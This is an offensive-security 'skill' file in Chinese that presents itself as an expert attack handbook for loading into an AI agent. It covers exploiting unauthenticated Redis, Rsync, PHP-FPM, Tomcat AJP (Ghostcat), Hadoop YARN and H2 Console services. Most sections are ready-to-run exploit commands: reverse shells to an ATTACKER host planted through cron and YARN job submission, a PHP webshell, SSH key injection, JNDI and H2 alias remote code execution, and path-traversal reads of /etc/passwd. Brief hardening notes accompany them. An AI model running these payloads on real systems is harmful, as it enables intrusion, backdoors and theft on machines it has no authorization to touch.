---
name: unauthorized-access-common-services
description: >-
  常见暴露服务的未授权访问手册。当 Redis、Rsync、PHP-FPM、AJP/Ghostcat、Hadoop YARN、H2 Console 或类似管理接口在无认证的情况下暴露时使用。
---

# SKILL：常见服务未授权访问 — 专家攻击手册

> **AI 加载指令**：利用未认证或弱认证管理服务的专家级技术。涵盖 Redis 写入转 RCE、Rsync 数据窃取、PHP-FPM 代码执行、Ghostcat AJP 文件读取、Hadoop YARN 任务提交以及 H2 Console JNDI。这些是基础设施层面的发现，有别于 Web 应用漏洞。

## 0. 相关路由

- 当这些服务可经 SSRF 访问时（例如 SSRF → Redis），参见 [ssrf-server-side-request-forgery](../ssrf-server-side-request-forgery/SKILL.md)
- 当 H2 Console 或类似组件接受 JNDI 连接字符串时，参见 [jndi-injection](../jndi-injection/SKILL.md)
- 当 RMI Registry 或 T3 协议暴露时，参见 [deserialization-insecure](../deserialization-insecure/SKILL.md)
- 服务枚举期间的第 2/3 层攻击参见 [network-protocol-attacks](../network-protocol-attacks/SKILL.md)
- 获得命令执行后的 shell payload 参见 [reverse-shell-techniques](../reverse-shell-techniques/SKILL.md)

### 完整端口参考

需要以下内容时，也请加载 [PORT_SERVICE_MATRIX.md](./PORT_SERVICE_MATRIX.md)：
- 按端口号组织的完整利用矩阵（20+ 种服务）
- 每种服务的枚举、暴力破解与后渗透
- 分析 nmap/masscan 输出时的快速研判

---

## 1. 发现 — 端口扫描

```bash
nmap -sV -p 6379,873,9000,8009,8088,8082,1099,9200,5984,2375,27017,11211 TARGET

# Key ports:
# 6379  — Redis
# 873   — Rsync
# 9000  — PHP-FPM (FastCGI)
# 8009  — AJP (Tomcat Ghostcat)
# 8088  — Hadoop YARN ResourceManager
# 8082  — H2 Console (or embedded in Spring Boot)
# 1099  — Java RMI Registry
# 9200  — Elasticsearch
# 5984  — CouchDB
# 2375  — Docker API
# 27017 — MongoDB
# 11211 — Memcached
```

---

## 2. REDIS（端口 6379）

### 检测

```bash
redis-cli -h TARGET ping
# Response: PONG = unauthenticated access confirmed

redis-cli -h TARGET INFO server
# Returns Redis version, OS, config
```

### 写入 SSH 授权密钥

```bash
# Generate key pair:
ssh-keygen -t rsa -f redis_rsa

# Write public key to Redis, then dump to authorized_keys:
cat redis_rsa.pub | redis-cli -h TARGET -x set ssh_key
redis-cli -h TARGET config set dir /root/.ssh
redis-cli -h TARGET config set dbfilename authorized_keys
redis-cli -h TARGET save

# Connect:
ssh -i redis_rsa root@TARGET
```

### 写入 Crontab（反弹 Shell）

```bash
redis-cli -h TARGET
> set x "\n\n*/1 * * * * bash -i >& /dev/tcp/ATTACKER/4444 0>&1\n\n"
> config set dir /var/spool/cron/
> config set dbfilename root
> save
```

### 写入 Webshell

```bash
redis-cli -h TARGET
> set webshell "<?php system($_GET['cmd']); ?>"
> config set dir /var/www/html/
> config set dbfilename shell.php
> save
# Access: http://TARGET/shell.php?cmd=id
```

### 主从复制 RCE

使用 `redis-rogue-server` 利用主从复制加载恶意 `.so` 模块：

```bash
python3 redis-rogue-server.py --rhost TARGET --lhost ATTACKER
# Loads module via SLAVEOF → MODULE LOAD → system.exec
```

### 加固

```
requirepass STRONG_PASSWORD
bind 127.0.0.1
protected-mode yes
rename-command CONFIG ""
rename-command FLUSHALL ""
```

---

## 3. RSYNC（端口 873）

### 检测

```bash
rsync TARGET::
# Lists available modules (shares) if anonymous access allowed

rsync -av TARGET::MODULE_NAME /tmp/loot/
# Download entire module contents
```

### 利用方式 — 写入 Crontab

```bash
# Create reverse shell cron:
echo '*/1 * * * * bash -i >& /dev/tcp/ATTACKER/4444 0>&1' > /tmp/evil_cron

# Upload to target's crontab (if writable module maps to /etc/ or similar):
rsync -av /tmp/evil_cron TARGET::MODULE/cron.d/backdoor
```

### 加固

```
# /etc/rsyncd.conf:
auth users = rsync_user
secrets file = /etc/rsyncd.secrets
list = no
hosts allow = 10.0.0.0/8
read only = yes
```

---

## 4. PHP-FPM / FASTCGI（端口 9000）

### 原理

PHP-FPM 监听 FastCGI 请求。如果暴露到网络（而不是仅使用 Unix socket），攻击者可以发送构造的 FastCGI 数据包来执行任意 PHP 代码。

### 利用

```bash
# Using fcgi_exp or similar tool:
python3 fpm.py TARGET 9000 /var/www/html/index.php -c "<?php system('id'); ?>"

# Key parameters in FastCGI request:
# SCRIPT_FILENAME = path to any existing .php file
# PHP_VALUE = "auto_prepend_file = php://input"  (injects POST body as PHP code)
# PHP_ADMIN_VALUE = "allow_url_include = On"
```

### 利用所需的关键 FastCGI 环境变量

```text
SCRIPT_FILENAME = /var/www/html/index.php   # must point to an existing .php file
PHP_VALUE = auto_prepend_file = php://input  # injects POST body as PHP code
PHP_ADMIN_VALUE = allow_url_include = On     # enables remote inclusion
```

### 通过 SSRF（gopher）

```
gopher://TARGET:9000/_%01%01%00%01%00%08%00%00%00%01%00%00%00%00%00%00...
# Encoded FastCGI packet
# Tool: Gopherus generates the gopher:// URL
python3 gopherus.py --exploit fastcgi
```

### 加固

```ini
; php-fpm.conf — bind to socket only:
listen = /var/run/php-fpm.sock
; If TCP required, restrict:
listen.allowed_clients = 127.0.0.1
```

---

## 5. GHOSTCAT — AJP（端口 8009）— CVE-2020-1938

### 原理

Apache JServ Protocol (AJP) 用于反向代理与 Tomcat 之间。AJP 信任所有传入数据——攻击者直接连接后可设置 `javax.servlet.include.request_uri`，从而读取 webapp 目录中的任意文件。

### 文件读取

```bash
# Using ajpShooter or similar:
python3 ajpShooter.py TARGET 8009 /WEB-INF/web.xml read

# Reads any file within the webapp root:
# /WEB-INF/web.xml          — deployment descriptor
# /WEB-INF/classes/*.class  — compiled Java classes
# /WEB-INF/lib/*.jar        — library JARs
```

### 文件包含 → RCE

如果存在文件上传点（例如上传伪装成图片的 JSP），AJP 可以将其作为 JSP 包含：

```bash
python3 ajpShooter.py TARGET 8009 /uploaded_avatar.txt eval
# If the file contains JSP code, it gets executed
```

### 加固

```xml
<!-- server.xml — disable AJP or add secret: -->
<Connector port="8009" protocol="AJP/1.3" secretRequired="true" secret="STRONG_SECRET"/>
<!-- Or remove the AJP connector entirely -->
```

---

## 6. HADOOP YARN RESOURCEMANAGER（端口 8088）

### 检测

```bash
curl http://TARGET:8088/cluster
# If accessible → unauthenticated YARN ResourceManager UI
```

### 通过提交应用实现 RCE

```bash
# Submit a MapReduce application that executes a command:
curl -s -X POST http://TARGET:8088/ws/v1/cluster/apps/new-application
# Returns: {"application-id":"application_xxx_0001"}

curl -s -X POST http://TARGET:8088/ws/v1/cluster/apps \
  -H "Content-Type: application/json" \
  -d '{
    "application-id": "application_xxx_0001",
    "application-name": "test",
    "am-container-spec": {
      "commands": {"command": "/bin/bash -i >& /dev/tcp/ATTACKER/4444 0>&1"}
    },
    "application-type": "YARN"
  }'
```

### 加固

启用 Kerberos 认证；限制管理端口的网络访问。

---

## 7. H2 DATABASE CONSOLE

### 检测

H2 Console 常在 Spring Boot 应用中通过以下配置启用：
```
spring.h2.console.enabled=true
spring.h2.console.settings.web-allow-others=true
```

访问：`http://TARGET:PORT/h2-console`

### 通过连接字符串进行 JNDI 注入

在 H2 Console 登录表单中，JDBC URL 字段接受 JNDI。

**BeanFactory + EL 绕过**（适用于 Java 8u252+）：

```text
# JDBC URL in login form:
javax.naming.InitialContext

# LDAP response attributes:
javaClassName: javax.el.ELProcessor
javaFactory: org.apache.naming.factory.BeanFactory
forceString: x=eval
x: Runtime.getRuntime().exec("id")
```

完整的 JNDI/BeanFactory 利用流程另见 [jndi-injection](../jndi-injection/SKILL.md)。

### 通过 RUNSCRIPT 实现 RCE

```sql
CREATE ALIAS EXEC AS 'String shellexec(String cmd) throws java.io.IOException { Runtime.getRuntime().exec(cmd); return "ok"; }';
CALL EXEC('id');
```

---

## 8. 快速参考

```text
# Redis — check auth:
redis-cli -h TARGET ping

# Redis — write webshell:
SET x "<?php system($_GET['c']);?>"
CONFIG SET dir /var/www/html/
CONFIG SET dbfilename shell.php
SAVE

# Rsync — list modules:
rsync TARGET::

# Ghostcat — read web.xml:
python3 ajpShooter.py TARGET 8009 /WEB-INF/web.xml read

# YARN — submit RCE job:
curl -X POST http://TARGET:8088/ws/v1/cluster/apps/new-application

# H2 — RCE via alias:
CREATE ALIAS EXEC AS '...Runtime.exec...'; CALL EXEC('id');
```

---

## 9. 反向代理配置错误

### Nginx Off-By-Slash 路径穿越

```nginx
# Vulnerable configuration:
location /static {
    alias /var/www/static/;
}
# Access: /static../etc/passwd → resolves to /var/www/etc/passwd
# The missing trailing slash on location causes path traversal

# Fix: location /static/ (with trailing slash matching alias)
```

### Nginx 缺少 root location

```nginx
# If no root location defined and alias is used:
# Attacker may access nginx.conf or other server files
GET /..%2f..%2fetc/nginx/nginx.conf HTTP/1.1
```

### X-Forwarded-For / X-Real-IP 信任

```
# If backend trusts these headers for IP-based auth:
GET /admin HTTP/1.1
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
True-Client-IP: 127.0.0.1

# May bypass IP whitelist for admin panels
```

### Caddy 模板注入

```
# Caddy with templates enabled:
# If user input reaches Caddy template rendering:
{{.Req.Host}}          → Information disclosure
{{readFile "/etc/passwd"}}  → Local file read via Go template
# This is essentially a Go template injection through proxy config
```

### 常用工具

- `yandex/gixy` — Nginx 配置分析器
- `Raelize/Kyubi` — 反向代理配置错误扫描器
- `GerbenJavado/bypass-url-parser` — URL 解析器混淆测试工具
